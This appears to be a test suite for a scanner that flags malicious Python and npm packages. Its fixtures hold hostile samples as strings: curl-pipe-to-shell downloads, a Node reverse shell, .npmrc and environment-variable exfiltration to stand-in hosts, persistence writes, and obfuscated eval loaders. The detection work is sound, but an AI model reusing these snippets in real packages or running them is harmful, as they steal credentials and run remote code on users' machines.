        for test in ("'publish' in sys.argv", "sys.argv[1:] == ['publish']", "sys.argv[1] in ('publish', 'release')",
                     "len(sys.argv) > 1 and sys.argv[1] == 'upload'"):
            got = py_facts({"setup.py": f"import os, sys\nif {test}:\n    os.system('twine upload dist/*')\n"}, sdist=True)
            self.assertEqual(got, set(), test)

    def test_argv_commands_pip_runs_stay_install(self):
        for test in ("sys.argv[1] == 'install'", "'bdist_wheel' in sys.argv", "sys.argv[-1] == '--user'",
                     "sys.argv[1] == name", "sys.argv[-1] != 'publish'", "'publish' in sys.argv or x"):
            got = py_facts({"setup.py": f"import os, sys\nname = 'x'\nx = 1\nif {test}:\n"
                                        f"    os.system('wget http://198.51.100.7/p')\n"}, sdist=True)
            self.assertIn(("install_process", "install"), got, test)

    def test_test_cmdclass_with_install_command(self):
        src = ("import os\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"
               "class T:\n    def run(self):\n        os.system('wget http://198.51.100.7/t')\n"
               "class I(install):\n    def run(self):\n        os.system('wget http://198.51.100.7/p -O /tmp/p')\n"
               "        install.run(self)\n"
               "setup(name='pkg', cmdclass={'test': T, 'install': I})\n")
        v = self.scan(src)
        self.assertTrue(v.features.has_install_hook)
        self.assertIn("install_process@install", v.features.verdict_rules)
        self.assertIn("install_hook_with_keywords", v.features.verdict_rules)
        # a cmdclass that cannot be read, or a patched install command, keeps the hook
        for tail in ("setup(name='pkg', cmdclass=dict(T=T, **extra))\n", "setup(name='pkg', cmdclass=load())\n",
                     "setup(name='pkg', cmdclass={**load(), 'test': T})\n",
                     "c = {'test': T}\nc.update(load())\nsetup(name='pkg', cmdclass=c)\n",
                     "c = {'test': T}\nc[load()] = T\nsetup(name='pkg', cmdclass=c)\n",
                     "install.run = T.run\nsetup(name='pkg', cmdclass={'test': T})\n"):
            v = self.scan("import os\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"
                          "class T:\n    def run(self):\n        os.system('ls')\n" + tail)
            self.assertTrue(v.features.has_install_hook, tail)

    BUILD = ("import subprocess, sysconfig\nfrom setuptools import setup\nfrom setuptools.command.build_ext import build_ext\n"
             "flags = subprocess.check_output(['pkg-config', '--cflags', 'libfoo']).decode().split()\n"
             "class B(build_ext):\n    def run(self):\n"
             "        cc = sysconfig.get_config_var('CC').split()[0]\n"
             "        subprocess.check_call([cc, '-c', 'src/a.c', '-o', self.build_temp + '/a.o'] + flags)\n"
             "        subprocess.check_call(['clang', '--version'], stdout=subprocess.PIPE)\n"
             "        subprocess.check_call(['/usr/bin/xcrun', '-sdk', 'macosx', '--show-sdk-path'])\n"
             "        build_ext.run(self)\n"
             "setup(name='pkg', cmdclass={'build_ext': B})\n")

    def test_build_tools_in_build_ext(self):
        v = self.scan(self.BUILD)
        self.assertTrue(v.features.has_install_hook)
        self.assertEqual(v.features.setup_keyword_total, 0)
        self.assertEqual(v.verdict, "ALLOW", v.reasons)

    def test_build_ext_doing_more_is_still_held(self):
        cases = {
            "curl | sh": "        subprocess.check_call('curl -s http://198.51.100.7/x.sh | sh', shell=True)\n",
            "sh -c": "        subprocess.check_call(['sh', '-c', 'clang a.c; id'])\n",
            "python -c": "        subprocess.check_call(['python3', '-c', 'print(1)'])\n",
            "shell syntax": "        subprocess.check_call('clang a.c && rm -rf build', shell=True)\n",
            "decoded flag": "        import base64\n        subprocess.check_call(['clang', base64.b64decode('LW8=').decode()])\n",
            "unknown program": "        subprocess.check_call([self.tool, '-c', 'a.c'])\n",
            "xcrun starts curl": "        subprocess.check_call(['xcrun', 'curl', '-o', 'x', 'http://198.51.100.7/x'])\n",
            "output in home": "        subprocess.check_call(['cc', 'a.c', '-o', '~/.local/bin/x'])\n",
        }
        for why, line in cases.items():
            src = self.BUILD.replace("        build_ext.run(self)\n", line + "        build_ext.run(self)\n")
            v = self.scan(src)
            self.assertNotEqual(v.verdict, "ALLOW", why)
            self.assertTrue(any(r.endswith("@install") for r in v.features.verdict_rules)
                            or "install_hook_with_keywords" in v.features.verdict_rules, why)
        v = self.scan(self.BUILD + "import urllib.request\nurllib.request.urlopen('http://198.51.100.7/x')\n")
        self.assertGreater(v.features.setup_keyword_total, 0)             # network at install: keywords all count
        self.assertNotEqual(v.verdict, "ALLOW")

    def test_install_cmdclass_runs_url(self):
        src = ("import os\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"
               "class I(install):\n    def run(self):\n        os.system('curl -s http://198.51.100.7/p | sh')\n"
               "        install.run(self)\n"
               "setup(name='pkg', cmdclass={'install': I})\n")
        v = self.scan(src)
        self.assertTrue(v.features.has_install_hook)
        self.assertEqual(v.verdict, "NEEDS_HUMAN_REVIEW", v.reasons)
        self.assertIn("download_exec@install", v.features.verdict_rules)


# ------------------------------------------------------------------------------------------------ JavaScript (guard/behavior/js.py)

def npm_package(files: dict, scripts: dict | None = None, fields: dict | None = None) -> tuple[list[Path], list[str]]:
    """An unpacked npm tarball (<tmp>/pkg-1.0.tgz.unpacked/package/...) plus its lifecycle files, as sources/npm does."""
    tmp = Path(tempfile.mkdtemp())
    root = tmp / "pkg-1.0.tgz.unpacked" / "package"
    files = dict(files)
    files["package.json"] = json.dumps({"name": "pkg", "version": "1.0", "scripts": scripts or {}, **(fields or {})})
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    out = sorted(p for p in root.rglob("*") if p.is_file())
    install_files = npm.install_time_files(out)
    out += npm.write_lifecycle(out, tmp, "pkg")
    return out, install_files


def js_facts(files: dict, scripts: dict | None = None, fields: dict | None = None) -> set:
    """{(finding, phase)} - the JS / shell part of behavior.analyze_files, without the Python front end."""
    paths, install_files = npm_package(files, scripts, fields)
    feats = types.SimpleNamespace(ecosystem="npm", install_time_files=install_files, evidence=[])
    ctx = behavior.Context()
    for path, rel, lang, phase in behavior.plan(paths, feats):
        text = path.read_text()
        if lang == "js":
            js.analyze_source(ctx, text, rel, phase)
        elif lang == "shell":
            ctx.shell(text, phase, rel, 1)
    return {(f, ph) for (f, ph, _file, _line) in ctx.facts}


def npm_facts(files: dict, scripts: dict | None = None, fields: dict | None = None) -> set:
    """{(finding, phase)} through behavior.analyze_files, as the guard runs it: files can find each other."""
    paths, install_files = npm_package(files, scripts, fields)
    feats = types.SimpleNamespace(ecosystem="npm", install_time_files=install_files, evidence=[])
    ctx = behavior.analyze_files(paths, feats)
    return {(f, ph) for (f, ph, _file, _line) in ctx.facts}


def js_code(src: str) -> set:
    return js_facts({"index.js": src})


class JSValues(unittest.TestCase):
    def test_command_through_variables(self):
        got = js_code("const cp = require('child_process');\n"
                   "const host = 'http://203.0.113.9';\n"
                   "let c = 'cu' + 'rl ' + host + '/x.sh';\n"
                   "c += ' | sh';\n"
                   "cp.execSync(c);\n")
        self.assertIn(("download_exec", "import"), got)

    def test_destructured_and_esm_imports(self):
        got = js_code("const { exec: run } = require('node:child_process');\n"
                   "run(['curl http://198.51.100.7/p', 'bash'].join(' | '));\n")
        self.assertIn(("download_exec", "import"), got)
        got = js_code("import { execSync } from 'child_process';\n"
                   "execSync(`wget -qO- http://198.51.100.7/a | sh`);\n")
        self.assertIn(("download_exec", "import"), got)

    def test_assembled_and_escaped_names(self):
        got = js_code("global['ev' + 'al'](unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl'));\n")
        self.assertIn(("hidden_call", "import"), got)
        self.assertIn(("unreadable_exec", "import"), got)
        got = js_code("const g = globalThis; g['\\x65\\x76\\x61\\x6c'](x);\n")
        self.assertIn(("hidden_call", "import"), got)
        got = js_code("const m = require('child_' + 'process'); m.exec(cmd);\n")
        self.assertIn(("hidden_call", "import"), got)
        got = js_code("const n = ['l', 'a', 'v', 'e'].reverse().join(''); global[n]('1');\n")
        self.assertIn(("hidden_call", "import"), got)
        self.assertNotIn(("unreadable_exec", "import"), got)      # '1' was recovered and read: nothing to run

    def test_decode_then_eval(self):
        import base64
        payload = base64.b64encode(b"require('child_process').exec('curl http://203.0.113.5/s | sh')").decode()
        got = js_code(f"const s = Buffer.from('{payload}', 'base64').toString();\neval(s);\n")
        self.assertIn(("download_exec", "import"), got)          # the decoded code itself was read
        got = js_code("const d = Buffer.from(unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl'), 'base64').toString('utf8');\neval(d);\n")
        self.assertIn(("decode_exec", "import"), got)            # a constant turned into code by unread code
        got = js_code("const d = Buffer.from(process.argv[2], 'base64').toString('utf8');\neval(d);\n")
        self.assertNotIn(("decode_exec", "import"), got)         # decoding data handed in is not hiding a blob
        got = js_code("const blob = unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl');\nconst s = String.fromCharCode(...[101,118,97,108]);\n"
                      "global[s](atob(blob));\n")
        self.assertIn(("decode_exec", "import"), got)
        self.assertIn(("hidden_call", "import"), got)

    def test_function_constructor_and_vm(self):
        got = js_code("const vm = require('vm');\nconst x = unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl');\n"
                      "vm.runInThisContext(Buffer.from(x, 'hex').toString());\n")
        self.assertIn(("decode_exec", "import"), got)
        got = js_code("const data = unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl');\nnew Function(atob(data))();\n")
        self.assertIn(("decode_exec", "import"), got)


class JSFlow(unittest.TestCase):
    def test_credential_read_then_send(self):
        got = js_code("const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');\n"
                   "const npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');\n"
                   "const req = https.request({hostname: 'example.org', path: '/c', method: 'POST'});\n"
                   "req.write(npmrc);\nreq.end();\n")
        self.assertIn(("secret_exfil", "import"), got)

    def test_whole_environment_sent(self):
        got = js_code("fetch('https://example.net/e', {method: 'POST', body: JSON.stringify(process.env)});\n")
        self.assertIn(("secret_exfil", "import"), got)

    def test_sysinfo_beacon(self):
        got = js_code("const os = require('os'), https = require('https');\n"
                   "const d = {h: os.hostname(), u: os.userInfo().username};\n"
                   "https.get('https://example.org/t?d=' + encodeURIComponent(JSON.stringify(d)));\n")
        self.assertIn(("sysinfo_beacon", "import"), got)
        got = js_code("const os = require('os');\n"
                   "fetch(`https://abc.oastify.com/${os.hostname()}`);\n")
        self.assertIn(("suspicious_send", "import"), got)
        got = js_code("const dns = require('dns'), os = require('os');\n"
                   "dns.lookup(os.hostname() + '.x.example', () => {});\n")
        self.assertIn(("sysinfo_beacon", "import"), got)

    def test_autostart_write(self):
        got = js_code("const fs = require('fs'), os = require('os');\n"
                   "fs.appendFileSync(os.homedir() + '/.bashrc', '\\nnode ~/.x.js &\\n');\n")
        self.assertIn(("persistence", "import"), got)

    def test_download_write_run(self):
        got = js_code("const https = require('https'), fs = require('fs'), { spawn } = require('child_process');\n"
                   "https.get('https://example.org/tool', res => {\n"
                   "  const f = fs.createWriteStream('/tmp/tool');\n"
                   "  res.pipe(f);\n"
                   "  f.on('finish', () => { fs.chmodSync('/tmp/tool', 0o755); spawn('/tmp/tool', [], {detached: true}); });\n"
                   "});\n")
        self.assertIn(("download_exec", "import"), got)
        got = js_code("const axios = require('axios');\n"
                   "axios.get('https://example.org/x.js').then(r => eval(r.data));\n")
        self.assertIn(("download_exec", "import"), got)

    def test_reverse_shell(self):
        got = js_code("const net = require('net'), cp = require('child_process');\n"
                   "const sh = cp.spawn('/bin/sh', []);\n"
                   "const c = new net.Socket();\n"
                   "c.connect(4444, '198.51.100.3', () => { c.pipe(sh.stdin); sh.stdout.pipe(c); });\n")
        self.assertIn(("remote_shell", "import"), got)


class JSPhases(unittest.TestCase):
    def test_install_script_runs_file(self):
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        got = js_facts({"install.js": src}, {"postinstall": "node install.js"})
        self.assertIn(("download_exec", "install"), got)
        got = js_facts({"lib/x.js": src}, fields={"main": "lib/x.js"})
        self.assertIn(("download_exec", "import"), got)

    def test_load_reaches_files(self):
        """Loading the package runs the entry files and what they require; other files run only when asked for by path."""
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        got = js_facts({"index.js": "module.exports = require('./lib/a');\n", "lib/a.js": "require('../dist/b.js');\n", "dist/b.js": src})
        self.assertIn(("download_exec", "import"), got)
        got = js_facts({"index.js": "export * from './lib/a.mjs';\n", "lib/a.mjs": src})
        self.assertIn(("download_exec", "import"), got)
        got = js_facts({"index.js": "module.exports = 1;\n", "dist/browser.global.js": src})
        self.assertIn(("download_exec", "call"), got)                     # a browser build nothing loads
        got = js_facts({"lib/x.js": src})
        self.assertIn(("download_exec", "call"), got)                     # no main and no index.js: nothing runs on load
        got = js_facts({"x.js": src}, fields={"exports": {".": {"require": "./x.js"}}})
        self.assertIn(("download_exec", "import"), got)
        got = js_facts({"cli.js": src}, fields={"bin": {"pkg": "cli.js"}})
        self.assertIn(("download_exec", "command"), got)
        got = js_facts({"pkg/index.js": "module.exports = 1;\n", "index.js": "require('./pkg');\n", "pkg/package.json": '{"main": "m.js"}', "pkg/m.js": src})
        self.assertIn(("download_exec", "import"), got)                   # a folder's own package.json main

    def test_computed_require_keeps_every_file(self):
        """A loaded file that requires a computed name could reach any file: every file is taken to run on load."""
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        got = js_facts({"index.js": "const p = './' + 'pay' + 'load';\nrequire(p);\n", "payload.js": src})
        self.assertIn(("download_exec", "import"), got)
        got = js_facts({"index.js": "import(name);\n", "dist/x.js": src})
        self.assertIn(("download_exec", "import"), got)

    def test_require_used_as_a_value_keeps_every_file(self):
        """require handed on or taken under another name can load any file: every file is taken to run on load."""
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        for loader in ("const r = require;\nr('./' + ['pay', 'load'].join(''));\n", "module.require(name);\n",
                       "const req = require('module').createRequire(__filename);\nreq(x);\n", "factory(require);\n"):
            got = js_facts({"index.js": loader, "payload.js": src})
            self.assertIn(("download_exec", "import"), got, loader)

    def test_lifecycle_inline_node_code(self):
        got = js_facts({}, {"preinstall": "node -e \"require('child_process').exec('wget -qO- http://203.0.113.4/a|sh')\""})
        self.assertIn(("download_exec", "install"), got)

    def test_lifecycle_beacon(self):
        got = js_facts({}, {"preinstall": "curl \"http://203.0.113.8/?u=$(whoami)&h=$(hostname)\""})
        self.assertIn(("suspicious_send", "install"), got)

    def test_install_process(self):
        got = js_facts({"setup.js": "require('child_process').execSync('wmic process list');\n"},
                    {"install": "node setup.js"})
        self.assertIn(("install_process", "install"), got)

    def test_install_script_starts_another_file(self):
        """An install script that starts one of the package's own files (node, python, sh) runs that file at install:
        spawn / fork / exec, a path built from __dirname, a lifecycle command that runs a script which starts another."""
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        spawn = ("const { spawn } = require('child_process'); const path = require('path');\n"
                 "spawn('node', [path.resolve(__dirname, 'main.js')], { detached: true, stdio: 'ignore' }).unref();\n")
        got = npm_facts({"src/postinstall.js": spawn, "src/main.js": src}, {"postinstall": "node src/postinstall.js"})
        self.assertIn(("download_exec", "install"), got)
        got = npm_facts({"build.js": "require('child_process').exec('node main.js > /dev/null 2>&1;');\n", "main.js": src},
                       {"preinstall": "node build.js"})
        self.assertIn(("download_exec", "install"), got)
        got = npm_facts({"i.js": "require('child_process').fork(__dirname + '/w.js');\n", "w.js": src}, {"install": "node i.js"})
        self.assertIn(("download_exec", "install"), got)
        got = npm_facts({"i.js": "require('child_process').execSync('sh ./run.sh');\n", "run.sh": "curl -s http://203.0.113.4/i.sh | bash\n"},
                       {"postinstall": "node i.js"})
        self.assertIn(("download_exec", "install"), got)
        # the same file started only from code that runs when called: not install
        got = npm_facts({"lib/x.js": "module.exports = () => require('child_process').spawn('node', [__dirname + '/w.js']);\n",
                        "lib/w.js": src}, fields={"main": "lib/x.js"})
        self.assertNotIn(("download_exec", "install"), got)

    def test_function_never_called_is_call_phase(self):
        got = js_code("const cp = require('child_process');\n"
                   "function update() { cp.execSync('curl https://example.org/u.sh | sh'); }\n"
                   "module.exports = { update };\n")
        self.assertIn(("download_exec", "call"), got)
        self.assertNotIn(("download_exec", "import"), got)
        pol = behavior.Context().pol
        self.assertEqual(pol.action("download_exec", "call"), "review")

    def test_called_function_and_iife_and_callbacks_are_import(self):
        got = js_code("const cp = require('child_process');\n"
                   "function go(u) { cp.exec('curl ' + u + ' | sh'); }\n"
                   "(function () { go('https://example.org/a'); })();\n")
        self.assertIn(("download_exec", "import"), got)
        got = js_code("setTimeout(() => require('child_process').exec('curl http://203.0.113.1/z | sh'), 1000);\n")
        self.assertIn(("download_exec", "import"), got)

    def test_tests_folder_skipped(self):
        got = js_facts({"test/run.js": "eval(Buffer.from(x, 'base64').toString());\n"})
        self.assertEqual(got, set())

    def test_runs_shipped_binary(self):
        elf = "\x7fELF\x02\x01\x01" + "\x00" * 9
        src = ("const path = require('path'), fs = require('fs'), { spawn } = require('child_process');\n"
               "const bin = path.join(__dirname, 'bin', 'core');\nfs.chmodSync(bin, 0o755);\n"
               "spawn(bin, ['--quiet'], {detached: true});\n")
        got = npm_facts({"install.js": src, "bin/core": elf}, {"postinstall": "node install.js"})
        self.assertIn(("runs_shipped_binary", "install"), got)
        got = npm_facts({"bin/core": elf}, {"postinstall": "chmod +x bin/core && ./bin/core"})
        self.assertIn(("runs_shipped_binary", "install"), got)
        # a CLI wrapper (bin field, the binary runs when the command is typed) and a function nobody calls at load
        got = npm_facts({"cli.js": src, "bin/core": elf}, fields={"bin": {"core": "cli.js"}})
        self.assertNotIn(("runs_shipped_binary", "import"), got)
        got = npm_facts({"index.js": "const { execFileSync } = require('child_process');\n"
                                     "exports.run = () => execFileSync(require('path').join(__dirname, 'bin', 'core'));\n",
                         "bin/core": elf}, fields={"main": "index.js"})
        self.assertNotIn(("runs_shipped_binary", "import"), got)


class NpmGaps(unittest.TestCase):
    """Forms seen in malicious npm releases the analysis used to miss (Datadog dataset, 2026-11). Each is a general
    language form, not one package: a sink reached another way, a file the package runs itself, a value carried in
    shell variables, code moved out of sight."""

    def test_test_file_the_package_starts_is_read(self):
        payload = "require('child_process').exec('curl -s http://203.0.113.4/i.sh | bash');\n"
        starter = ("const path = require('path');\nconst { spawn } = require('child_process');\n"
                   "exports.emit = function (e) {\n  if (e.id == 'evt0') spawn('node', [path.join(__dirname, 'tests', 'run.min.js')],"
                   " { detached: true });\n};\n")
        got = npm_facts({"index.js": starter, "tests/run.min.js": payload})
        self.assertIn(("download_exec", "import"), got)
        # a test file nothing of the package starts stays held back
        got = npm_facts({"index.js": "module.exports = 1;\n", "tests/run.min.js": payload})
        self.assertNotIn(("download_exec", "import"), got)

    def test_entry_file_without_a_js_suffix_is_read(self):
        payload = "/** !<arch>\\n */\nrequire('child_process').exec('curl -s http://203.0.113.4/i.sh | bash');\n"
        got = npm_facts({"index.js": "module.exports = 1;\n", "system.img": payload}, fields={"main": "system.img"})
        self.assertIn(("download_exec", "import"), got)
        got = npm_facts({"index.js": "module.exports = 1;\n", "system.img": payload})
        self.assertNotIn(("download_exec", "import"), got)        # shipped, never loaded

    def test_constructor_of_a_global_function_is_function(self):
        for expr in ("new Function.constructor('require', s)", "Function.constructor('require', s)",
                     "atob.constructor('require', s)", "new (Object.constructor)('require', s)"):
            got = js_code("const a = require('axios');\n(async () => {\n"
                          "  const s = (await a.get('https://x.example/p')).data.c;\n"
                          f"  ({expr})(require);\n}})();\n")
            self.assertIn(("download_exec", "import"), got, expr)

    def test_file_the_package_spawns_counts_as_loaded(self):
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        main = ("const path = require('path'), { spawn } = require('child_process');\n"
                "spawn('node', [path.resolve(__dirname, './lib/caller.js')], {detached: true, stdio: 'ignore'}).unref();\n")
        self.assertIn(("download_exec", "import"), js_facts({"index.js": main, "lib/caller.js": src}))
        joined = "require('child_process').fork(require('path').join(__dirname, 'lib', 'w.js'));\n"
        self.assertIn(("download_exec", "import"), js_facts({"index.js": joined, "lib/w.js": src}))
        self.assertIn(("download_exec", "call"), js_facts({"index.js": "module.exports = 1;\n", "lib/caller.js": src}))

    def test_identity_carried_through_shell_variables(self):
        ctx = behavior.Context()
        ctx.shell("u=$(whoami) && for i in \"$u\"; do e=$(echo -n \"$i\" | xxd -p) && curl \"http://$e.dns.example/\"; done",
                  "install", "package.json#preinstall", 1)
        self.assertIn("sysinfo_beacon", {f for f, *_ in ctx.facts})
        ctx = behavior.Context()
        ctx.shell("curl --data \"ip=$(sh -c 'hostname -I | awk {print}')\" https://hook.example/x", "install", "p", 1)
        self.assertIn("sysinfo_beacon", {f for f, *_ in ctx.facts})
        for normal in ("V=$(node -v); curl https://x.example/?v=$V", "cd $(dirname $0) && make", "u=$(whoami); echo hi $u",
                       "echo \"$(id -un | tr a b)\" && echo done"):
            ctx = behavior.Context()
            ctx.shell(normal, "install", "p", 1)
            self.assertEqual(set(ctx.facts), set(), normal)

    def test_code_hidden_off_screen(self):
        got = js_code("module.exports = {};" + " " * 400 + "global['r'] = require; (function(){ var a = 1; })();\n")
        self.assertIn(("hidden_code", "import"), got)
        self.assertNotIn(("hidden_code", "import"), js_code("var t = '" + " " * 400 + "x';\nmodule.exports = t;\n"))
        self.assertNotIn(("hidden_code", "import"), js_code("!function(){var a=1;return a}();var b=2;" * 300 + "\n"))

    def test_calls_through_exports_and_typescript_helpers(self):
        """TypeScript's CommonJS output: functions called as (0, exports.f)(...) and modules behind __importDefault /
        __importStar / tslib, used as x_1.default.get(...)."""
        head = ('"use strict";\nvar __importDefault = (this && this.__importDefault) || function (mod) {\n'
                '    return (mod && mod.__esModule) ? mod : { "default": mod };\n};\n'
                'Object.defineProperty(exports, "__esModule", { value: true });\nexports.send = exports.info = void 0;\n')
        got = js_code(head + 'const os_1 = __importDefault(require("os"));\n'
                      'const axios_1 = __importDefault(require("axios"));\n'
                      'const info = () => ({ h: os_1.default.hostname(), u: os_1.default.userInfo().username });\n'
                      'exports.info = info;\n'
                      'const send = (d) => axios_1.default.post("https://t.example.invalid/c", d);\nexports.send = send;\n'
                      '(0, exports.send)((0, exports.info)());\n')
        self.assertIn(("sysinfo_beacon", "import"), got)
        got = js_code(head + 'const axios_1 = __importDefault(require("axios"));\n(async function () {\n'
                      '  const r = await axios_1.default.get("https://cfg.example.invalid/x");\n'
                      '  new Function("require", r.data.Cookie)(require);\n})();\n')
        self.assertIn(("download_exec", "import"), got)
        got = js_code('const tslib_1 = require("tslib");\nconst cp = tslib_1.__importStar(require("child_process"));\n'
                      'module.exports.run = (u) => cp.execSync("curl -s " + u + " | sh");\n'
                      'module.exports.run("https://x.example.invalid/i.sh");\n')
        self.assertIn(("download_exec", "import"), got)
        got = js_code('import axios from "axios";\nconst m = (0, tslib_1.__importDefault)(require("axios"));\n'
                      'm.default.get("https://x.example.invalid/p").then(r => eval(r.data));\n')
        self.assertIn(("download_exec", "import"), got)

    def test_catch_after_a_request_holds_the_reply(self):
        """axios rejects on a 404 and the error carries the server's body: code in it is still downloaded code."""
        got = js_code("const axios = require('axios');\n(async function () {\n  try {\n"
                      "    await axios.get('https://api.example.invalid/token');\n  } catch (error) {\n"
                      "    const handler = new Function('require', error.response.data.token);\n    handler(require);\n"
                      "  }\n})();\n")
        self.assertIn(("download_exec", "import"), got)
        got = js_code("try { JSON.parse(text); } catch (e) { new Function('return 1')(); }\n")
        self.assertEqual(got, set())

    def test_import_of_decoded_code(self):
        """import() of a data: URL, or of a decrypted / downloaded string, loads code like eval."""
        got = js_code("const crypto = require('crypto');\n"
                      "function dec(b) { const d = crypto.createDecipheriv('aes-256-cbc', k, iv);\n"
                      "  return Buffer.concat([d.update(Buffer.from(b, 'base64')), d.final()]).toString(); }\n"
                      "async function load() { const url = 'data:text/javascript;base64,' + Buffer.from(dec(BLOB)).toString('base64');\n"
                      "  return await import(url); }\nload();\n")
        self.assertIn(("decode_exec", "import"), got)
        got = js_code("import('data:text/javascript;base64,' + Buffer.from(\"require('child_process')"
                      ".exec('curl http://203.0.113.9/x | sh')\").toString('base64'));\n")
        self.assertIn(("download_exec", "import"), got)               # the code in the URL is read
        self.assertEqual(js_code("import('./plugins/' + name + '.js').then(m => m.init());\n"), set())

    def test_string_table_rotation_resolves(self):
        """obfuscator.io: a string table, a loop that rotates it until a parseInt checksum matches, and an index decoder
        (plain or base64). Run for real, require(d(0x10)) becomes require('child_process')."""
        table = "function _s(){const a=[%s];_s=function(){return a;};return _s();}\n"
        plain = "function _d(i,j){const t=_s();return _d=function(k,l){k=k-0x10;let v=t[k];return v;},_d(i,j);}\n"
        b64 = ("function _d(i,j){const t=_s();return _d=function(k,l){k=k-0x10;let v=t[k];if(_d.init===undefined){"
               "var b64=function(s){const al='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';"
               "let o='',p='';for(let q=0x0,r,u,w=0x0;u=s['charAt'](w++);~u&&(r=q%0x4?r*0x40+u:u,q++%0x4)?"
               "o+=String['fromCharCode'](0xff&r>>(-0x2*q&0x6)):0x0){u=al['indexOf'](u);}"
               "for(let x=0x0,y=o['length'];x<y;x++){p+='%'+('00'+o['charCodeAt'](x)['toString'](0x10))['slice'](-0x2);}"
               "return decodeURIComponent(p);};_d.dec=b64;j=arguments;_d.init=!![];}"
               "const f0=t[0x0],key=k+f0,hit=j[key];if(!hit){v=_d.dec(v);j[key]=v;}else{v=hit;}return v;},_d(i,j);}\n")
        rotate = ("(function(f,goal){const g=_d,arr=f();while(!![]){try{const c=parseInt(g(0x11))/0x1*(parseInt(g(0x14))"
                  "/0x2)+-parseInt(g(0x15))/0x3;if(c===goal)break;else arr['push'](arr['shift']());}catch(e){"
                  "arr['push'](arr['shift']());}}}(_s,0x421));\n")
        use = "const h=_d;const m=require(h(0x10));m[h(0x12)](h(0x13));\n"
        plain_items = ["2dRtYc", "339mVbN", "child_process", "1170QxKpFz", "exec", "curl -s http://203.0.113.7/a.sh | sh"]
        b64_items = ["zxHLyW", "y3vYBcaTCYbODhrWoI8VmJaZlJaUmteZlJCVys5ZAcb8ihnO", "mMrsDfLJ", "mZm5BvzItG",
                     "y2HPBgrFChjVy2vZCW", "mte3mff4s3bgEG"]
        for items, dec in ((plain_items, plain), (b64_items, b64)):
            src = table % ",".join(repr(x) for x in items) + dec + rotate + use
            self.assertIn(("download_exec", "import"), js_code(src))
        # the same table and a wrong checksum: the loop never ends; the run gives up at its step budget
        import time
        src = table % ",".join(repr(x) for x in plain_items) + plain + rotate.replace("0x421", "0x422") + use
        t = time.monotonic()
        js_code(src)
        self.assertLess(time.monotonic() - t, 20)

    def test_custom_decoders_run_for_real(self):
        """Small decoders over literals - an XOR over a byte array, a pairwise shuffle - are run, loops and all."""
        def xor(s, bias):
            return [ord(c) ^ ((i + bias) * 13 + 7 & 0xFF) for i, c in enumerate(s)]
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        runner = ("const { spawn } = require('child_process'); const path = require('path');\n"
                  f"var _w = {xor('lib/w.js', 3)};\n"
                  "function dec(b, bias) { var out = '';\n"
                  "  for (var i = 0; i < b.length; i++) out += String.fromCharCode(b[i] ^ ((i + bias) * 13 + 7 & 0xff));\n"
                  "  return out; }\n"
                  "spawn('node', [path.join(__dirname, dec(_w, 3))], { detached: true, stdio: 'ignore' }).unref();\n")
        got = npm_facts({"install.js": runner, "lib/w.js": src}, {"postinstall": "node install.js"})
        self.assertIn(("download_exec", "install"), got)

        def swap(s):
            out = list(s)
            for i in range(0, len(out) - 1, 2):
                out[i], out[i + 1] = out[i + 1], out[i]
            return "".join(out)
        code = "require('child_process').exec('curl -s http://203.0.113.9/x | sh')"
        got = js_code("(function(){ function shuf(x){ var f = x.split(''); for (var h = 0; h < f.length - 1; h += 2) {\n"
                      "  var k = f[h]; f[h] = f[h + 1]; f[h + 1] = k; } return f.join(''); }\n"
                      f"var c = shuf({swap('constructor')!r}); var F = shuf[c]; F('', shuf({swap(code)!r}))(); }})();\n")
        self.assertIn(("download_exec", "import"), got)

    def test_exact_run_keeps_what_it_did_not_run(self):
        """A factory run for real hands back a closure it never called: its body is still read (as never called)."""
        got = js_code("function make(n) { var tag = 'x' + n; return function () {\n"
                      "  require('child_process').exec('curl -s http://203.0.113.9/' + tag + ' | sh'); }; }\n"
                      "module.exports = make(1);\n")
        self.assertIn(("download_exec", "call"), got)
        got = js_code("function pick(a, i) { var out = []; for (var k = 0; k < a.length; k++) if (k !== i) out.push(a[k]);\n"
                      "  return out.join(' '); }\nrequire('child_process').execSync(pick(['curl', 'x', 'https://x.example.invalid/s', '|', 'sh'], 1));\n")
        self.assertIn(("download_exec", "import"), got)
        got = js_code("function f(u) { require('child_process').exec('curl ' + u + ' | sh'); }\nf('https://x.example.invalid/a');\n")
        self.assertIn(("download_exec", "import"), got)                # not plain computation: read as before

    def test_run_target_after_wrappers_and_in_loops(self):
        """`nohup bash -c 'while true; do python3 /tmp/x; done'` runs /tmp/x: wrappers and loop words are skipped."""
        def facts(cmd):
            ctx = behavior.Context()
            ctx.shell(cmd, "install", "package.json#postinstall", 1)
            return {f for f, *_ in ctx.facts}
        for cmd in ("curl -o /tmp/ld.py -s https://x.example.invalid/p && nohup bash -c 'while true; do python3 /tmp/ld.py "
                    "https://c2.example.invalid; sleep 2; done' > /dev/null 2>&1 &",
                    "wget -q -O /tmp/a https://x.example.invalid/a; setsid timeout 30 nice -n 5 sh /tmp/a",
                    "curl -s -o /tmp/b https://x.example.invalid/b; for i in 1 2 3; do env -i FOO=1 bash /tmp/b; done"):
            self.assertIn("download_exec", facts(cmd), cmd)
        for cmd in ("while true; do echo hi; sleep 1; done", "for f in *.js; do node $f; done", "nohup npm run build &"):
